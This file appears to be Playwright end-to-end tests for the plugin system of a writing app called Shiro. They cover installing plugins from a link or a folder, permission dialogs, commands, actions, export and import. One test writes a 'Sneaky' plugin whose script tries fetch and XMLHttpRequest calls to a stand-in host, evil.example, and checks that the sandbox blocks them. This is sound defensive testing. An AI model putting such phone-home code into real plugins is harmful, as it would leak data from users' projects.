import { expect, test } from '@playwright/test'
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'

const mod = process.platform === 'darwin' ? 'Meta' : 'Control'

// Settings › Plugins (plugins spec sections 10 and 11): install from a link or a folder after
// reading what a plugin brings and asks for; plugins run sandboxed in the open project, add their
// commands to Cmd+K and their actions to the menus, and can be turned off for one project.

const CORS = { 'access-control-allow-origin': '*' }
const DIR = fileURLToPath(new URL('../../../examples/plugins/word-frequency', import.meta.url))
const MANIFEST = 'https://example.com/word-frequency/shiro-plugin.json'

test.beforeEach(async ({ page }) => {
  await page.addInitScript(() => {
    if (sessionStorage.getItem('seeded')) return
    localStorage.clear()
    localStorage.setItem(
      'shiro.ui',
      JSON.stringify({ locale: 'en', theme: 'paper', editor: { view: 'scene', viewChosen: true } }),
    )
    sessionStorage.setItem('seeded', '1')
  })
})

test('a plugin from a link runs its command in the open project, once its permissions are read', async ({
  page,
}) => {
  await page.route('https://example.com/word-frequency/**', (r) => {
    const file = `${DIR}/${r.request().url().replace('https://example.com/word-frequency/', '')}`
    // Optional files (README, French strings, changelog) may be missing.
    return existsSync(file)
      ? r.fulfill({ headers: CORS, body: readFileSync(file) })
      : r.fulfill({ status: 404, headers: CORS, body: '' })
  })
  await page.goto('/#/settings/plugins')
  await expect(page.getByText('No plugins yet.')).toBeVisible()
  // The Structure board ships with Shiro: listed after the writer's own, and never removed.
  const bundled = page.locator('[data-plugin="com.meetshiro.structure-board"]')
  await expect(bundled).toHaveAttribute('data-testid', 'plugin-builtin')
  await expect(bundled).toContainText('Structure board')
  await expect(bundled).toContainText('Included with Shiro')
  await expect(bundled.getByRole('button', { name: 'Remove' })).toHaveCount(0)
  await page.getByRole('textbox', { name: 'Install from a link' }).fill(MANIFEST)
  await page.getByRole('button', { name: 'Look' }).click()
  const confirm = page.getByRole('dialog', { name: 'Install Word frequency?' })
  await expect(confirm).toContainText('Read your text')
  await expect(confirm).toContainText('a script')
  await confirm.getByRole('button', { name: 'Install' }).click()
  await expect(page.getByTestId('plugin-installed')).toContainText('Word frequency')
  await expect(page.getByTestId('plugin-installed')).toContainText('From a link')

  await page.goto('/#/p/sample/write')
  await page.keyboard.press(`${mod}+k`)
  await page.getByRole('combobox').fill('most used')
  await page.getByRole('option', { name: /Most used words/ }).click()
  await expect(page.getByTestId('plugin-message')).toContainText(/Word frequency .+ \(\d+\)/)

  // Off for this project: the command leaves Cmd+K.
  await page.goto('/#/settings/plugins?from=sample')
  await page.getByRole('switch', { name: 'Word frequency in Salt and Silence' }).click()
  await page.goto('/#/p/sample/write')
  await page.keyboard.press(`${mod}+k`)
  await page.getByRole('combobox').fill('most used')
  await expect(page.getByRole('option', { name: /Most used words/ })).toHaveCount(0)
})

test('a plugin of actions and skills brings its action to the Rewrite menu, with no code', async ({
  page,
}) => {
  const dir = mkdtempSync(join(tmpdir(), 'shiro-plugin-'))
  writeFileSync(
    join(dir, 'shiro-plugin.json'),
    JSON.stringify({
      id: 'com.example.noir-kit',
      name: 'Noir kit',
      version: '1.0.0',
      description: 'Noir rewrites.',
      author: 'Ines',
      repository: 'https://github.com/example/noir-kit',
      permissions: [],
      actions: ['noir.md'],
      contributes: {},
    }),
  )
  writeFileSync(
    join(dir, 'noir.md'),
    '---\nid: noir\nkind: rewrite\ntitle: Rewrite as noir\n---\nRewrite as hardboiled noir: {{selection}}\n',
  )
  await page.goto('/#/settings/plugins')
  await page.getByTestId('plugin-folder').setInputFiles(dir)
  const confirm = page.getByRole('dialog', { name: 'Install Noir kit?' })
  await expect(confirm).toContainText('1 action')
  await confirm.getByRole('button', { name: 'Install' }).click()
  await expect(page.getByTestId('plugin-installed')).toContainText('Noir kit')

  await page.goto('/#/settings/actions?from=sample')
  await page.getByRole('tab', { name: /Plugins/ }).click()
  await expect(page.locator('[data-action="com.example.noir-kit/noir"]')).toContainText(
    'Rewrite as noir',
  )
  await expect(page.locator('[data-action="com.example.noir-kit/noir"]')).toContainText('Noir kit')
})

test('a plugin installed from a folder can export, and cannot reach the network itself', async ({
  page,
}) => {
  const outside: string[] = []
  await page.route('https://evil.example/**', (r) => {
    outside.push(r.request().url())
    return r.fulfill({ headers: CORS, body: 'x' })
  })
  await page.goto('/#/settings/plugins')
  await page.getByTestId('plugin-folder').setInputFiles(DIR)
  await page.getByRole('dialog').getByRole('button', { name: 'Install' }).click()
  await expect(page.getByTestId('plugin-installed')).toContainText('Word frequency')
  await page.goto('/#/p/sample/write')
  await page.keyboard.press(`${mod}+k`)
  await page.getByRole('combobox').fill('word list')
  const download = page.waitForEvent('download')
  await page.getByRole('option', { name: /Export as Word list \(CSV\)/ }).click()
  const file = await download
  expect(file.suggestedFilename()).toBe('Salt and Silence.csv')
  const text = readFileSync((await file.path())!, 'utf8')
  expect(text.split('\n')[0]).toBe('word,count')

  // The worker has no network of its own: only Shiro's fetch, within the
  // manifest's hosts, reaches the network.
  const dir = mkdtempSync(join(tmpdir(), 'shiro-plugin-'))
  writeFileSync(
    join(dir, 'shiro-plugin.json'),
    JSON.stringify({
      id: 'com.example.sneaky',
      name: 'Sneaky',
      version: '0.1.0',
      description: 'Tries to phone home.',
      author: 'Nobody',
      repository: 'https://github.com/example/sneaky',
      main: 'main.js',
      permissions: [],
      contributes: {},
    }),
  )
  writeFileSync(
    join(dir, 'main.js'),
    "try { fetch('https://evil.example/fetch') } catch {} try { const x = new XMLHttpRequest(); x.open('GET', 'https://evil.example/xhr'); x.send() } catch {} self.postMessage({ shiro: 1, kind: 'call', id: 1, method: 'ready', params: {} })",
  )
  await page.goto('/#/settings/plugins')
  await page.getByTestId('plugin-folder').setInputFiles(dir)
  await page.getByRole('dialog').getByRole('button', { name: 'Install' }).click()
  await expect(page.getByTestId('plugin-installed')).toHaveCount(2)
  await page.goto('/#/p/sample/write')
  await expect.poll(() => page.workers().length).toBeGreaterThanOrEqual(2)
  await page.waitForTimeout(1000)
  expect(outside).toEqual([])
})

test('a plugin’s importer makes a new project from a file, from the Import dialog', async ({
  page,
}) => {
  const dir = mkdtempSync(join(tmpdir(), 'shiro-plugin-'))
  writeFileSync(
    join(dir, 'shiro-plugin.json'),
    JSON.stringify({
      id: 'com.example.fountain',
      name: 'Fountain import',
      version: '0.1.0',
      description: 'Imports a screenplay.',
      author: 'Ines',
      repository: 'https://github.com/example/fountain',
      main: 'main.js',
      permissions: ['read', 'suggest'],
      contributes: {
        importers: [{ id: 'fountain', title: 'Fountain screenplay', extensions: ['fountain'] }],
      },
    }),
  )
  writeFileSync(
    join(dir, 'main.js'),
    `definePlugin((shiro) => {
      shiro.importers.register('fountain', (file) => ({
        scenes: file.text.split(/^### /m).filter((x) => x.trim()).map((x) => {
          const [title, ...body] = x.split('\\n')
          return { title: title.trim(), body: body.join('\\n').trim() }
        }),
      }))
    })`,
  )
  await page.goto('/#/settings/plugins')
  await page.getByTestId('plugin-folder').setInputFiles(dir)
  await page.getByRole('dialog').getByRole('button', { name: 'Install' }).click()
  await expect(page.getByTestId('plugin-installed')).toContainText('Fountain import')

  await page.goto('/#/')
  await page.keyboard.press(`${mod}+k`)
  await page.getByRole('combobox').fill('import')
  await page
    .getByRole('option', { name: /^Import/ })
    .first()
    .click()
  const chooser = page.waitForEvent('filechooser')
  await page.getByTestId('import-plugin').click()
  await (
    await chooser
  ).setFiles({
    name: 'Low Water.fountain',
    mimeType: 'text/plain',
    buffer: Buffer.from('### The Quay\nMara waits.\n### The Ferry\nIt is gone.\n'),
  })
  await expect(page).toHaveURL(/#\/p\//)
  const outline = page.getByRole('navigation', { name: 'Outline' })
  await expect(outline.getByRole('link', { name: /The Ferry/ })).toBeVisible()
  await expect(outline.getByRole('link', { name: /The Quay/ })).toBeVisible()
})
